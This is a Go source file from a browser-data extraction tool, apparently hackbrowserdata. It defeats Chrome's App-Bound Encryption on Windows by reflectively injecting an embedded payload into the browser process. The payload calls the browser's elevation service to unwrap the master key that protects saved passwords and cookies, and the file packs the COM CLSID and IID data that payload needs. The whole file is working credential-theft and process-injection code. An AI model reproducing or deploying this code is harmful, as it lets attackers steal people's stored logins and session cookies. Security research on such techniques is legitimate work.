//go:build windows

package abe

import (
	"encoding/base64"
	"encoding/binary"
	"fmt"

	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/injector"
	"github.com/moond4rk/hackbrowserdata/internal/abe/native/bootstrap"
	"github.com/moond4rk/hackbrowserdata/internal/abe/payload"
	"github.com/moond4rk/hackbrowserdata/internal/log"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

// DecryptKey asks installation's elevation service to unwrap encryptedKey by injecting the payload into the browser.
func DecryptKey(encryptedKey []byte, installation *Installation) ([]byte, error) {
	packedElevator, err := packElevator(installation.Elevator)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	payloadBytes, err := payload.Get()
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	exePath, err := winapi.ExecutablePath(installation.ExecutableName, installation.ExecutablePaths)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	env := map[string]string{
		bootstrap.EnvEncryptedKey: base64.StdEncoding.EncodeToString(encryptedKey),
		bootstrap.EnvElevator:     base64.StdEncoding.EncodeToString(packedElevator),
	}

	key, err := injector.Inject(exePath, payloadBytes, env)
	if err != nil {
		return nil, fmt.Errorf("abe: inject into %s: %w", exePath, err)
	}
	log.Debugf("abe: retrieved %s master key via reflective injection", installation.ExecutableName)
	return key, nil
}

// packElevator writes the HBD_ABE_IDS blob abe_extractor.c reads, at the offsets bootstrap_layout.h fixes.
func packElevator(elevator Elevator) ([]byte, error) {
	clsid, err := windows.GUIDFromString(elevator.CLSID)
	if err != nil {
		return nil, fmt.Errorf("elevator CLSID %q: %w", elevator.CLSID, err)
	}
	if len(elevator.IIDs) == 0 || len(elevator.IIDs) > bootstrap.MaxIIDs {
		return nil, fmt.Errorf("elevator %q has %d IIDs, want 1 to %d", elevator.CLSID, len(elevator.IIDs), bootstrap.MaxIIDs)
	}

	blob := make([]byte, bootstrap.ElevatorIIDsOffset+len(elevator.IIDs)*bootstrap.GUIDSize)
	blob[bootstrap.ElevatorSlotOffset] = elevator.Slot
	blob[bootstrap.ElevatorCountOffset] = byte(len(elevator.IIDs))
	copy(blob[bootstrap.ElevatorCLSIDOffset:], guidBytes(clsid))
	for i, iid := range elevator.IIDs {
		guid, err := windows.GUIDFromString(iid)
		if err != nil {
			return nil, fmt.Errorf("elevator IID %q: %w", iid, err)
		}
		copy(blob[bootstrap.ElevatorIIDsOffset+i*bootstrap.GUIDSize:], guidBytes(guid))
	}
	return blob, nil
}

// guidBytes uses the in-memory GUID layout, so the payload copies it straight into a GUID.
func guidBytes(guid windows.GUID) []byte {
	buf := make([]byte, bootstrap.GUIDSize)
	binary.LittleEndian.PutUint32(buf[0:], guid.Data1)
	binary.LittleEndian.PutUint16(buf[4:], guid.Data2)
	binary.LittleEndian.PutUint16(buf[6:], guid.Data3)
	copy(buf[8:], guid.Data4[:])
	return buf
}
